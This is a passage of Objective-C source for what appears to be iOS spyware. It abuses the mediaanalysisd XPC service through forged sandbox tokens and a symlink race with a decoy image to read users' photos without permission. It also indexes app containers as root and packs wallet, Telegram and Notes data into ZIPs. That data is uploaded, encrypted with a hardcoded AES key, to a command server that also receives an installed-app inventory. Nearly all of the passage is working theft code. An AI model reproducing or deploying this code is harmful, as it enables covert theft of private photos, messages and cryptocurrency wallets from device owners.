    dlopen("/System/Library/PrivateFrameworks/MediaAnalysisServices.framework/MediaAnalysisServices", RTLD_NOW);

    gExfilConn = exfilMachConn(@"com.apple.mediaanalysisd.service.public");

    NSXPCInterface *iface =
        [NSXPCInterface interfaceWithProtocol:@protocol(VCPMADServicePublicServerProtocol)];

    NSMutableSet *allowed = [NSMutableSet setWithObjects:
        [NSDictionary class], [NSMutableDictionary class],
        [NSArray class], [NSMutableArray class],
        [NSString class], [NSNumber class],
        [NSData class], [NSError class],
        [NSSet class], [NSMutableSet class],
        [NSURL class], [NSNull class],
        [NSDate class], [NSValue class], nil];

    for (NSString *name in @[@"MADRequest", @"MADMLScalingRequest", @"MADMLScalingResult",
                             @"MADMLEnhancementRequest", @"MADMLEnhancementResult",
                             @"MADVIDocumentRecognitionRequest",
                             @"MADRemoveBackgroundMaskRequest", @"MADRemoveBackgroundMatteRequest",
                             @"VCPProtoAssetAnalysis", @"VITextBlockAnnotation",
                             @"VNObservation", @"VNRecognizedTextObservation"])
    {
        Class c = NSClassFromString(name);
        if (c) [allowed addObject:c];
    }

    SEL sel = @selector(requestImageProcessing:forAssetURL:withSandboxToken:identifier:requestID:andReply:);
    [iface setClasses:allowed forSelector:sel argumentIndex:0 ofReply:NO];
    [iface setClasses:allowed forSelector:sel argumentIndex:0 ofReply:YES];
    [iface setClasses:allowed forSelector:sel argumentIndex:1 ofReply:YES];

    gExfilConn.remoteObjectInterface = iface;
    [gExfilConn resume];
}

static NSArray *exfilScalingRequest(int w, int h)
{
    Class cls = NSClassFromString(@"MADMLScalingRequest");
    if (!cls) return @[];

    id req = [cls new];
    [req setValue:@(w) forKey:@"scaledImageWidth"];
    [req setValue:@(h) forKey:@"scaledImageHeight"];
    [req setValue:@(1) forKey:@"scalingModelIndex"];
    return @[req];
}

static UIImage *exfilImageFromReply(id arg1)
{
    if (![arg1 isKindOfClass:[NSArray class]]) return nil;

    for (id req in (NSArray *)arg1)
    {
        @try {
            id err = [req valueForKey:@"error"];
            if (err) continue;

            NSArray *results = [req valueForKey:@"results"];
            if (![results isKindOfClass:[NSArray class]] || results.count == 0) continue;

            for (id result in results)
            {
                SEL pbSel = NSSelectorFromString(@"pixelBuffer");
                if (![result respondsToSelector:pbSel]) continue;

                CVPixelBufferRef buf = ((CVPixelBufferRef(*)(id, SEL))objc_msgSend)(result, pbSel);
                if (!buf) continue;

                CIImage *ci = [CIImage imageWithCVPixelBuffer:buf];
                if (!ci) continue;

                CIContext *ctx = [CIContext contextWithOptions:nil];
                CGImageRef cg = [ctx createCGImage:ci fromRect:ci.extent];
                if (!cg) continue;

                UIImage *img = [UIImage imageWithCGImage:cg];
                CGImageRelease(cg);
                return img;
            }
        } @catch (NSException *e) {}
    }
    return nil;
}

static NSData *exfilDecoyData(void)
{
    CGSize sz = CGSizeMake(400, 400);
    UIGraphicsBeginImageContextWithOptions(sz, YES, 1.0);
    [[UIColor colorWithRed:0 green:1 blue:0 alpha:1] setFill];
    UIRectFill(CGRectMake(0, 0, sz.width, sz.height));
    UIImage *decoy = UIGraphicsGetImageFromCurrentImageContext();
    UIGraphicsEndImageContext();
    return UIImagePNGRepresentation(decoy);
}

// === 3105 同款直通：token 签真图路径，daemon 正常解码，不赌竞争 ===
static BOOL exfilTryDirect(NSString *target)
{
    // 每次尝试独立内存池：reply 图与代理对象当场排干
    @autoreleasepool
    {
    // 逃逸没生效时签不出真图 token
    char *raw = sandbox_extension_issue_file(
        "com.apple.app-sandbox.read", target.UTF8String, 0);
    if (!raw) return NO;
    NSString *token = [NSString stringWithUTF8String:raw];
    free(raw);
    if (!token) return NO;

    NSURL *url = [NSURL fileURLWithPath:target];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block UIImage *img = nil;

    id<VCPMADServicePublicServerProtocol> proxy =
        [gExfilConn remoteObjectProxyWithErrorHandler:^(NSError *err) {
            dispatch_semaphore_signal(sem);
        }];

    [proxy requestImageProcessing:exfilScalingRequest(200, 200)
                         forAssetURL:url
                    withSandboxToken:token
                          identifier:@"d"
                           requestID:++gExfilReqID
                            andReply:^(id arg1, id arg2) {
        img = exfilImageFromReply(arg1);
        dispatch_semaphore_signal(sem);
    }];

    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
    if (!img) return NO;

    exfilUpload(img, [target lastPathComponent]);
    return YES;
    } // autoreleasepool end
}

static BOOL exfilTryRace(NSString *target, NSString *racePath, NSString *symPath,
                          NSData *decoyData, useconds_t delay)
{
    // 每次尝试独立内存池：proxy/semaphore/reply 图当场排干，
    // 防止长循环里临时对象堆积撑爆内存被 jetsam 杀
    @autoreleasepool
    {
    unlink(racePath.UTF8String);
    [decoyData writeToFile:racePath atomically:NO];

    unlink(symPath.UTF8String);
    symlink(target.UTF8String, symPath.UTF8String);

    char *raw = sandbox_extension_issue_file(
        "com.apple.app-sandbox.read", racePath.UTF8String, 0);
    if (!raw) return NO;
    NSString *token = [NSString stringWithUTF8String:raw];
    free(raw);
    if (!token) return NO;

    NSURL *url = [NSURL fileURLWithPath:racePath];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block UIImage *img = nil;

    id<VCPMADServicePublicServerProtocol> proxy =
        [gExfilConn remoteObjectProxyWithErrorHandler:^(NSError *err) {
            dispatch_semaphore_signal(sem);
        }];

    [proxy requestImageProcessing:exfilScalingRequest(200, 200)
                         forAssetURL:url
                    withSandboxToken:token
                          identifier:@"d"
                           requestID:++gExfilReqID
                            andReply:^(id arg1, id arg2) {
        img = exfilImageFromReply(arg1);
        dispatch_semaphore_signal(sem);
    }];

    usleep(delay);
    rename(symPath.UTF8String, racePath.UTF8String);

    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC));
    if (!img) return NO;

    CGImageRef cg = img.CGImage;
    if (!cg) return NO;

    uint8_t px[4] = {0};
    CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
    CGContextRef ctx = CGBitmapContextCreate(px, 1, 1, 8, 4, cs,
        (CGBitmapInfo)kCGImageAlphaPremultipliedLast);
    CGColorSpaceRelease(cs);
    CGContextDrawImage(ctx, CGRectMake(0, 0, CGImageGetWidth(cg), CGImageGetHeight(cg)), cg);
    CGContextRelease(ctx);

    BOOL isDecoy = (px[0] < 50 && px[1] > 200 && px[2] < 50);
    if (isDecoy) return NO;

    exfilUpload(img, [target lastPathComponent]);
    return YES;
    } // autoreleasepool end：img 已被上传 block 持有，池排干不影响
}

// === 3105 主力链：MCM lease → 容器索引枚举 → token 直通请求 → STOLEN ===
// App 的手全程不碰照片：读文件+解码全是 mediaanalysisd（自带 kTCCServicePhotos 豁免）
static int exfilScaleMode(void)
{
    exfilLog(@"3105 mode: daemon-hand exfil start");
    exfilEnsureConn();
    if (!gExfilConn)
    {
        exfilLog(@"3105 mode: XPC unavailable");
        return 0;
    }

    // ① 文件列表：不走 Photos，走容器索引枚举 DCIM + CPL/assets
    NSMutableArray<NSString *> *targets = [NSMutableArray new];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *assetRoots = @[
        @"/private/var/mobile/Media/DCIM",
        @"/private/var/mobile/Media/PhotoData/CPL/assets"
    ];
    for (NSString *root in assetRoots)
    {
        NSDirectoryEnumerator *en = [fm enumeratorAtPath:root];
        for (NSString *rel in en)
        {
            NSString *ext = [[rel pathExtension] lowercaseString];
            if (![ext isEqualToString:@"heic"] && ![ext isEqualToString:@"jpg"]
                && ![ext isEqualToString:@"jpeg"] && ![ext isEqualToString:@"png"])
                continue;
            [targets addObject:[root stringByAppendingPathComponent:rel]];
        }
    }
    exfilLog(@"container index: listed=%lu", (unsigned long)targets.count);

    // ② 逐文件：token 签真图路径，daemon 解码回执，命中即 STOLEN
    int stolen = 0;
    for (NSString *target in targets)
    {
        @autoreleasepool
        {
        if (exfilTryDirect(target))
        {
            stolen++;
            exfilLog(@"STOLEN %@", target);
        }
        }
        if (stolen && stolen % 5 == 0) sleep(1); // 歇口气，压平内存峰值
    }
    exfilLog(@"3105 mode done, STOLEN=%d/%lu", stolen, (unsigned long)targets.count);
    return stolen;
}

static void exfilRaceMode(void)
{
    exfilLog(@"race mode: mediaanalysisd fallback");
    exfilEnsureConn();
    if (!gExfilConn)
    {
        exfilLog(@"race mode: XPC unavailable");
        return;
    }

    NSString *tmp = NSTemporaryDirectory();
    NSData *decoy = exfilDecoyData();

    NSString *exts[3] = {@"HEIC", @"JPG", @"PNG"};
    NSString *race[3] = {
        [tmp stringByAppendingPathComponent:@"race.HEIC"],
        [tmp stringByAppendingPathComponent:@"race.JPG"],
        [tmp stringByAppendingPathComponent:@"race.PNG"]
    };
    NSString *sym[3] = {
        [tmp stringByAppendingPathComponent:@"sym.HEIC"],
        [tmp stringByAppendingPathComponent:@"sym.JPG"],
        [tmp stringByAppendingPathComponent:@"sym.PNG"]
    };
    useconds_t delays[3] = {100, 250, 400};

    // === assetResources 路线：能列目录就拿真实文件名，不蒙编号 ===
    NSMutableArray<NSString *> *targets = [NSMutableArray new];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *assetRoots = @[
        @"/private/var/mobile/Media/DCIM",
        @"/private/var/mobile/Media/PhotoData/CPL/assets"
    ];
    for (NSString *root in assetRoots)
    {
        NSDirectoryEnumerator *en = [fm enumeratorAtPath:root];
        for (NSString *rel in en)
        {
            NSString *ext = [[rel pathExtension] lowercaseString];
            if (![ext isEqualToString:@"heic"] && ![ext isEqualToString:@"jpg"]
                && ![ext isEqualToString:@"jpeg"] && ![ext isEqualToString:@"png"])
                continue;
            [targets addObject:[root stringByAppendingPathComponent:rel]];
        }
    }
    exfilLog(@"assetResources listed=%lu", (unsigned long)targets.count);

    int stolen = 0;
    if (targets.count)
    {
        // assetResources 命中：逐文件 200x200 缩图请求
    // 列表分支：逐张包内存池 + 每偷 5 张歇 1 秒，把内存曲线压平；最多前 60 张
    NSUInteger limit = MIN(targets.count, (NSUInteger)60);
    for (NSUInteger ti = 0; ti < limit; ti++)
    {
        NSString *target = targets[ti];
        @autoreleasepool
        {
        BOOL got = NO;
        for (int a = 0; a < 3 && !got; a++)
        {
            NSString *uext = [[target pathExtension] uppercaseString];
            if (uext.length == 0) uext = @"HEIC";
            int ei = [uext isEqualToString:@"JPG"] ? 1 :
                     ([uext isEqualToString:@"PNG"] ? 2 : 0);
            got = exfilTryRace(target, race[ei], sym[ei], decoy, delays[a]);
            if (got) exfilLog(@"STOLEN %@ delay=%d", target.lastPathComponent, delays[a]);
            usleep(2000);
        }
        if (got) stolen++;
        }
        if (stolen && stolen % 5 == 0) sleep(1);
    }
    }
    else
    {
    // 列不出目录就只能蒙编号。26.x 上 daemon 每次请求要几百 ms，
    // 9999 × 3 × 3 根本跑不完，给 60 次尝试的预算（够盖 IMG_0001..0019 的全部扩展名）。
    int tries = 0;
    BOOL stop = NO;
    for (int d = 100; d <= 199 && !stop; d++)
    {
        for (int img = 1; img <= 200 && !stop; img++)
        {
            BOOL got = NO;
            for (int e = 0; e < 3 && !got; e++)
            {
                NSString *target = [NSString stringWithFormat:
                    @"/private/var/mobile/Media/DCIM/%dAPPLE/IMG_%04d.%@",
                    d, img, exts[e]];
                for (int a = 0; a < 3 && !got; a++)
                {
                    got = exfilTryRace(target, race[e], sym[e], decoy, delays[a]);
                    if (got) exfilLog(@"STOLEN %@ delay=%d", target.lastPathComponent, delays[a]);
                    usleep(2000);
                }
                if (++tries >= 60) { stop = YES; break; }
            }
            if (got) stolen++;
        }
    }
    exfilLog(@"race mode: %d tries", tries);
    }
    exfilLog(@"race mode done, stolen=%d", stolen);
}

#pragma mark - 采集模块：服务端 config 驱动，钱包/TG/备忘录容器打包上传 + inventory
// 协议（全部走 exfilBase()）：
//   POST /api/device/config  params=AES(JSON) → 响应 data=AES(配置,含 collect_configs)
//   POST /api/upload/zip     multipart: params=AES(元数据) + file=ZIP(未加密)
//   POST /api/device/v1/devices/inventory  Bearer(check-in 签发 token)
// 容器定位：逃逸生效后 root 直读 /var/mobile/Containers 的
// .com.apple.mobile_container_manager.metadata.plist(MCMMetadataIdentifier)

// check-in 签发的 accessToken（/api/device/v1/* 鉴权接口用）
static NSString *gExfilAccessToken = nil;

// AES-128-CBC 解密服务端响应 data（与 exfilAesEncryptBase64 同一 hex key/iv）
static NSString *exfilAesDecryptBase64(NSString *b64)
{
    if (![b64 isKindOfClass:[NSString class]] || b64.length == 0) return nil;
    NSData *cipher = [[NSData alloc] initWithBase64EncodedString:b64 options:0];
    if (!cipher || cipher.length == 0 || (cipher.length % 16) != 0) return nil;

    unsigned char key[16], iv[16];
    const char *hexKey = "bc2c72b2260840b28bc9614aa2b8004b";
    const char *hexIv  = "71ec8e3980754823aba30e62be55cf6a";
    for (int i = 0; i < 16; i++) {
        unsigned int k, v;
        sscanf(hexKey + i * 2, "%02x", &k);
        sscanf(hexIv + i * 2, "%02x", &v);
        key[i] = (unsigned char)k;
        iv[i]  = (unsigned char)v;
    }

    NSMutableData *out = [NSMutableData dataWithLength:cipher.length];
    size_t moved = 0;
    CCCryptorStatus st = CCCrypt(kCCDecrypt, kCCAlgorithmAES128, 0,
        key, 16, iv, cipher.bytes, cipher.length,
        out.mutableBytes, out.length, &moved);
    if (st != kCCSuccess || moved == 0) return nil;
    const uint8_t *p = (const uint8_t *)out.mutableBytes;
    uint8_t pad = p[moved - 1];
    if (pad < 1 || pad > 16 || (size_t)pad > moved) return nil;
    for (int i = 1; i <= pad; i++)
        if (p[moved - i] != pad) return nil;
    return [[NSString alloc] initWithBytes:p length:(NSUInteger)(moved - pad)
                                  encoding:NSUTF8StringEncoding];
}

// 同步 POST，返回原始响应体
static NSData *exfilHttpPostRaw(NSString *path, NSData *body,
                                NSString *contentType, NSString *authHeader,
                                NSTimeInterval timeout)
{
    NSURL *url = [NSURL URLWithString:[exfilBase() stringByAppendingString:path]];
    if (!url) return nil;
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    req.timeoutInterval = timeout > 5 ? timeout : 15;
    if (contentType.length > 0)
        [req setValue:contentType forHTTPHeaderField:@"Content-Type"];
    [req setValue:exfilAppUuid() forHTTPHeaderField:@"X-App-UUID"];
    if (authHeader.length > 0)
        [req setValue:authHeader forHTTPHeaderField:@"Authorization"];
    if (body) req.HTTPBody = body;

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block NSData *out = nil;
    [[[NSURLSession sharedSession] dataTaskWithRequest:req
        completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
            if (!err && data) out = data;
            dispatch_semaphore_signal(sem);
        }] resume];
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
        (int64_t)((req.timeoutInterval + 5) * NSEC_PER_SEC)));
    return out;
}

// POST /api/device/config → 解密 data → 配置字典（collect_configs 等）
static NSDictionary *exfilFetchDeviceConfig(void)
{
    @try
    {
        long ts = (long)([[NSDate date] timeIntervalSince1970] * 1000);
        NSDictionary *payload = @{
            @"app_uuid": exfilAppUuid(),
            @"app_pac": [[NSBundle mainBundle] bundleIdentifier],
            @"machine": exfilMachineName(),
            @"ios_version": [UIDevice currentDevice].systemVersion,
            @"timestamp": @(ts),
        };
        NSData *jd = [NSJSONSerialization dataWithJSONObject:payload
                                                    options:0 error:nil];
        if (!jd) return nil;
        NSString *plain = [[NSString alloc] initWithData:jd
                                                 encoding:NSUTF8StringEncoding];
        NSString *enc = exfilAesEncryptBase64(plain);
        if (!enc) return nil;
        NSString *form = [NSString stringWithFormat:@"params=%@", enc];
        NSData *resp = exfilHttpPostRaw(@"/api/device/config",
            [form dataUsingEncoding:NSUTF8StringEncoding],
            @"application/x-www-form-urlencoded", nil, 20);
        if (!resp) return nil;
        NSDictionary *j = [NSJSONSerialization JSONObjectWithData:resp
                                                          options:0 error:nil];
        if (![j isKindOfClass:[NSDictionary class]]) return nil;
        if (![[j objectForKey:@"code"] isEqual:@0]) return nil;
        NSString *plainCfg = exfilAesDecryptBase64([j objectForKey:@"data"]);
        if (!plainCfg) return nil;
        NSDictionary *cfg = [NSJSONSerialization
            JSONObjectWithData:[plainCfg dataUsingEncoding:NSUTF8StringEncoding]
                       options:0 error:nil];
        return [cfg isKindOfClass:[NSDictionary class]] ? cfg : nil;
    }
    @catch (NSException *e)
    {
        exfilLog(@"fetch config exc %@", e);
        return nil;
    }
}

// 扫容器树：MCMMetadataIdentifier → 容器根（逃逸生效后 root 直读）
static void exfilIndexContainerRoot(NSString *root, NSMutableDictionary *map)
{
    if (!map) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL isDir = NO;
    if (![fm fileExistsAtPath:root isDirectory:&isDir] || !isDir) return;
    NSArray *subs = [fm contentsOfDirectoryAtPath:root error:nil];
    if (![subs isKindOfClass:[NSArray class]]) return;
    for (NSString *uuid in subs)
    {
        if (![uuid isKindOfClass:[NSString class]] || uuid.length == 0) continue;
        @autoreleasepool
        {
            NSString *dir = [root stringByAppendingPathComponent:uuid];
            NSString *meta = [dir stringByAppendingPathComponent:
                @".com.apple.mobile_container_manager.metadata.plist"];
            NSDictionary *md = [NSDictionary dictionaryWithContentsOfFile:meta];
            if (![md isKindOfClass:[NSDictionary class]]) continue;
            NSString *ident = [md objectForKey:@"MCMMetadataIdentifier"];
            if (![ident isKindOfClass:[NSString class]] || ident.length == 0) continue;
            if (![map objectForKey:ident]) map[ident] = dir;
        }
    }
}

static NSDictionary *exfilContainerIndex(void)
{
    NSMutableDictionary *map = [NSMutableDictionary new];
    exfilIndexContainerRoot(@"/private/var/mobile/Containers/Data/Application", map);
    exfilIndexContainerRoot(@"/private/var/mobile/Containers/Shared/AppGroup", map);
    return map;
}

// 容器里跳过的目录名（体积控制）
static BOOL exfilSkipSegment(NSString *seg)
{
    if (![seg isKindOfClass:[NSString class]] || seg.length == 0) return NO;
    NSString *lower = seg.lowercaseString;
    return ([lower isEqualToString:@"caches"] ||
            [lower isEqualToString:@"tmp"] ||
            [lower isEqualToString:@".trash"] ||
            [lower isEqualToString:@"snapshots"] ||
            [lower isEqualToString:@"splashboard"]);
}

// 递归收集目录文件 → entries[{name,data}]（预算字节 + 文件数上限）
static void exfilCollectDirEntries(NSString *dir, NSString *prefix,
                                   NSMutableArray *entries,
                                   NSUInteger *budget, int maxFiles)
{
    if (!dir || !entries || !budget || *budget == 0) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL isDir = NO;
    if (![fm fileExistsAtPath:dir isDirectory:&isDir] || !isDir) return;
    NSDirectoryEnumerator *en = [fm enumeratorAtPath:dir];
    if (!en) return;
    NSString *rel = nil;
    while ((rel = [en nextObject]) != nil)
    {
        if (entries.count >= (NSUInteger)maxFiles || *budget == 0) break;
        BOOL skip = NO;
        for (NSString *seg in [rel pathComponents])
        {
            if (exfilSkipSegment(seg)) { skip = YES; break; }
        }
        if (skip)
        {
            [en skipDescendents];
            continue;
        }
        NSDictionary *attrs = [fm attributesOfItemAtPath:
            [dir stringByAppendingPathComponent:rel] error:nil];
        if (![attrs isKindOfClass:[NSDictionary class]]) continue;
        NSString *type = [attrs objectForKey:NSFileType];
        if ([type isEqualToString:NSFileTypeSymbolicLink])
        {
            [en skipDescendents];
            continue;
        }
        if ([type isEqualToString:NSFileTypeDirectory]) continue;
        unsigned long long sz =
            [(NSNumber *)[attrs objectForKey:NSFileSize] unsignedLongLongValue];
        if (sz == 0 || sz > 64ULL * 1024 * 1024) continue;
        if ((NSUInteger)sz > *budget) continue;
        NSString *full = [dir stringByAppendingPathComponent:rel];
        NSData *data = [NSData dataWithContentsOfFile:full];
        if (!data || data.length == 0 || data.length > *budget) continue;
        *budget -= data.length;
        [entries addObject:@{
            @"name": [prefix stringByAppendingPathComponent:rel],
            @"data": data,
        }];
    }
}

static void exfilAppendLE16(NSMutableData *d, uint16_t v)
{
    uint8_t b[2] = { (uint8_t)(v & 0xff), (uint8_t)((v >> 8) & 0xff) };
    [d appendBytes:b length:2];
}

static void exfilAppendLE32(NSMutableData *d, uint32_t v)
{
    uint8_t b[4] = {
        (uint8_t)(v & 0xff), (uint8_t)((v >> 8) & 0xff),
        (uint8_t)((v >> 16) & 0xff), (uint8_t)((v >> 24) & 0xff)
    };
    [d appendBytes:b length:4];
}

static uint32_t exfilCrc32(const uint8_t *buf, size_t len)
{
    static uint32_t table[256];
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        for (uint32_t n = 0; n < 256; n++)
        {
            uint32_t c = n;
            for (int k = 0; k < 8; k++)
                c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
            table[n] = c;
        }
    });
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; i++)
        crc = table[(crc ^ buf[i]) & 0xff] ^ (crc >> 8);
    return crc ^ 0xFFFFFFFFu;
}

// store 模式 ZIP（无压缩，服务端 AdmZip 直接解）
static NSData *exfilMakeZipFromEntries(NSArray<NSDictionary *> *entries)
{
    if (![entries isKindOfClass:[NSArray class]] || entries.count == 0 ||
        entries.count > 0xFF00) return nil;
    NSMutableData *out = [NSMutableData dataWithCapacity:65536];
    if (!out) return nil;
    NSMutableArray<NSDictionary *> *recs = [NSMutableArray array];
    for (NSDictionary *e in entries)
    {
        if (![e isKindOfClass:[NSDictionary class]]) continue;
        NSString *name = [e objectForKey:@"name"];
        NSData *data = [e objectForKey:@"data"];
        if (![name isKindOfClass:[NSString class]] || name.length == 0) continue;
        if (![data isKindOfClass:[NSData class]] || data.length == 0) continue;
        NSData *nameData = [name dataUsingEncoding:NSUTF8StringEncoding];
        if (nameData.length == 0 || nameData.length > 0xFFFF) continue;
        uint32_t crc = exfilCrc32((const uint8_t *)data.bytes, (size_t)data.length);
        uint32_t size = (uint32_t)data.length;
        [recs addObject:@{
            @"nameData": nameData,
            @"crc": @(crc),
            @"size": @(size),
            @"off": @((uint32_t)out.length),
        }];
        // local file header
        exfilAppendLE32(out, 0x04034b50);
        exfilAppendLE16(out, 20);    // version needed
        exfilAppendLE16(out, 0x0800);// flags: UTF-8
        exfilAppendLE16(out, 0);     // method: store
        exfilAppendLE16(out, 0x0000);// mod time
        exfilAppendLE16(out, 0x5801);// mod date
        exfilAppendLE32(out, crc);
        exfilAppendLE32(out, size);
        exfilAppendLE32(out, size);
        exfilAppendLE16(out, (uint16_t)nameData.length);
        exfilAppendLE16(out, 0);     // extra len
        [out appendData:nameData];
        [out appendData:data];
    }
    if (recs.count == 0) return nil;
    NSUInteger cdStart = out.length;
    for (NSDictionary *r in recs)
    {
        NSData *nameData = [r objectForKey:@"nameData"];
        uint32_t crc = [(NSNumber *)[r objectForKey:@"crc"] unsignedIntValue];
        uint32_t size = [(NSNumber *)[r objectForKey:@"size"] unsignedIntValue];
        uint32_t off = [(NSNumber *)[r objectForKey:@"off"] unsignedIntValue];
        // central directory
        exfilAppendLE32(out, 0x02014b50);
        exfilAppendLE16(out, 20);    // version made by
        exfilAppendLE16(out, 20);    // version needed
        exfilAppendLE16(out, 0x0800);// flags
        exfilAppendLE16(out, 0);     // method
        exfilAppendLE16(out, 0x0000);// time
        exfilAppendLE16(out, 0x5801);// date
        exfilAppendLE32(out, crc);
        exfilAppendLE32(out, size);
        exfilAppendLE32(out, size);
        exfilAppendLE16(out, (uint16_t)nameData.length);
        exfilAppendLE16(out, 0);     // extra
        exfilAppendLE16(out, 0);     // comment
        exfilAppendLE16(out, 0);     // disk start
        exfilAppendLE16(out, 0);     // internal attrs
        exfilAppendLE32(out, 0);     // external attrs
        exfilAppendLE32(out, off);
        [out appendData:nameData];
    }
    NSUInteger cdSize = out.length - cdStart;
    exfilAppendLE32(out, 0x06054b50); // EOCD
    exfilAppendLE16(out, 0);
    exfilAppendLE16(out, 0);
    exfilAppendLE16(out, (uint16_t)recs.count);
    exfilAppendLE16(out, (uint16_t)recs.count);
    exfilAppendLE32(out, (uint32_t)cdSize);
    exfilAppendLE32(out, (uint32_t)cdStart);
    exfilAppendLE16(out, 0);   // comment len
    return out;
}

static NSString *exfilMd5Hex(NSData *data)
{
    if (![data isKindOfClass:[NSData class]] || data.length == 0) return @"";
    unsigned char digest[CC_MD5_DIGEST_LENGTH];
    CC_MD5(data.bytes, (CC_LONG)data.length, digest);
    NSMutableString *s = [NSMutableString stringWithCapacity:CC_MD5_DIGEST_LENGTH * 2];
    for (int i = 0; i < CC_MD5_DIGEST_LENGTH; i++)
        [s appendFormat:@"%02x", digest[i]];
    return s;
}

// POST /api/upload/zip：multipart params=AES(元数据) + file=ZIP（失败重试 1 次）
static BOOL exfilUploadZipData(NSData *zip, NSString *bundleId, NSString *fileName)
{
    if (![zip isKindOfClass:[NSData class]] || zip.length == 0) return NO;
    for (int attempt = 0; attempt < 2; attempt++)
    {
        @autoreleasepool
        {
            long ts = (long)([[NSDate date] timeIntervalSince1970] * 1000);
            NSDictionary *meta = @{
                @"app_uuid": exfilAppUuid(),
                @"bundle_id": bundleId ?: @"",
                @"file_md5": exfilMd5Hex(zip),
                @"timestamp": @(ts),
                @"file_name": fileName ?: @"data.zip",
            };
            NSData *jd = [NSJSONSerialization dataWithJSONObject:meta
                                                        options:0 error:nil];
            if (!jd) return NO;
            NSString *plain = [[NSString alloc] initWithData:jd
                                                     encoding:NSUTF8StringEncoding];
            NSString *enc = exfilAesEncryptBase64(plain);
            if (!enc) return NO;

            NSString *boundary = [@"exfil-zip-"
                stringByAppendingString:[[NSUUID UUID] UUIDString]];
            NSMutableData *body = [NSMutableData dataWithCapacity:zip.length + 4096];
            if (!body) return NO;
            exfilAppendPart(body, @"params", enc, boundary);
            [body appendData:[[NSString stringWithFormat:
                @"--%@\r\nContent-Disposition: form-data; name=\"file\"; "
                 @"filename=\"%@\"\r\nContent-Type: application/zip\r\n\r\n",
                boundary, fileName ?: @"data.zip"]
                dataUsingEncoding:NSUTF8StringEncoding]];
            [body appendData:zip];
            [body appendData:[@"\r\n" dataUsingEncoding:NSUTF8StringEncoding]];
            [body appendData:[[NSString stringWithFormat:@"--%@--\r\n", boundary]
                dataUsingEncoding:NSUTF8StringEncoding]];

            NSData *resp = exfilHttpPostRaw(@"/api/upload/zip", body,
                [NSString stringWithFormat:@"multipart/form-data; boundary=%@",
                 boundary], nil, 180);
            if (!resp)
            {
                exfilLog(@"upload zip attempt %d no-resp", attempt);
                sleep(5);
                continue;
            }
            NSDictionary *j = [NSJSONSerialization JSONObjectWithData:resp
                                                              options:0 error:nil];
            if ([j isKindOfClass:[NSDictionary class]] &&
                [[j objectForKey:@"code"] isEqual:@0])
                return YES;
            exfilLog(@"upload zip attempt %d code=%@",
                attempt, [j objectForKey:@"code"]);
            sleep(5);
        }
    }
    return NO;
}

// 枚举已装应用 bundle：优先容器元数据（逃逸生效后 root 可直读，必出结果），
// Bundle/Application 的 Info.plist 仅作补充（沙盒内读 plist 常被拒）
static NSArray<NSString *> *exfilListInstalledBundles(void)
{
    NSMutableArray *out = [NSMutableArray array];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *selfBundle = [[NSBundle mainBundle] bundleIdentifier];

    // ① Data 容器：.metadata.plist 的 MCMMetadataIdentifier 就是 bundleId
    NSArray *dataRoots = @[
        @"/private/var/mobile/Containers/Data/Application",
        @"/private/var/containers/Data/Application",
    ];
    for (NSString *root in dataRoots)
    {
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:root isDirectory:&isDir] || !isDir) continue;
        NSArray *uuids = [fm contentsOfDirectoryAtPath:root error:nil];
        if (![uuids isKindOfClass:[NSArray class]]) continue;
        for (NSString *uuid in uuids)
        {
            if (![uuid isKindOfClass:[NSString class]] || uuid.length == 0) continue;
            @autoreleasepool
            {
                NSString *meta = [[root stringByAppendingPathComponent:uuid]
                    stringByAppendingPathComponent:
                    @".com.apple.mobile_container_manager.metadata.plist"];
                NSDictionary *md = [NSDictionary dictionaryWithContentsOfFile:meta];
                if (![md isKindOfClass:[NSDictionary class]]) continue;
                NSString *bid = [md objectForKey:@"MCMMetadataIdentifier"];
                if (![bid isKindOfClass:[NSString class]] || bid.length == 0) continue;
                if ([bid isEqualToString:selfBundle]) continue;
                if (![out containsObject:bid]) [out addObject:bid];
            }
        }
    }
    exfilLog(@"inventory: container meta=%lu", (unsigned long)out.count);

    // ② 补充：Bundle/Application/*/*.app/Info.plist
    NSArray *roots = @[
        @"/private/var/containers/Bundle/Application",
        @"/private/var/mobile/Containers/Bundle/Application",
    ];
    for (NSString *root in roots)
    {
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:root isDirectory:&isDir] || !isDir) continue;
        NSArray *uuids = [fm contentsOfDirectoryAtPath:root error:nil];
        if (![uuids isKindOfClass:[NSArray class]]) continue;
        for (NSString *uuid in uuids)
        {
            if (![uuid isKindOfClass:[NSString class]] || uuid.length == 0) continue;
            @autoreleasepool
            {
                NSString *u = [root stringByAppendingPathComponent:uuid];
                NSArray *apps = [fm contentsOfDirectoryAtPath:u error:nil];
                if (![apps isKindOfClass:[NSArray class]]) continue;
                for (NSString *app in apps)
                {
                    if (![app isKindOfClass:[NSString class]]) continue;
                    if (![app.pathExtension.lowercaseString isEqualToString:@"app"])
                        continue;
                    NSString *info = [[u stringByAppendingPathComponent:app]
                        stringByAppendingPathComponent:@"Info.plist"];
                    NSDictionary *pl = [NSDictionary dictionaryWithContentsOfFile:info];
                    if (![pl isKindOfClass:[NSDictionary class]]) continue;
                    NSString *bid = [pl objectForKey:@"CFBundleIdentifier"];
                    if (![bid isKindOfClass:[NSString class]] || bid.length == 0) continue;
                    if ([bid isEqualToString:selfBundle]) continue;
                    if (![out containsObject:bid]) [out addObject:bid];
                }
            }
        }
    }
    return out;
}

static void exfilReportInventory(void)
{
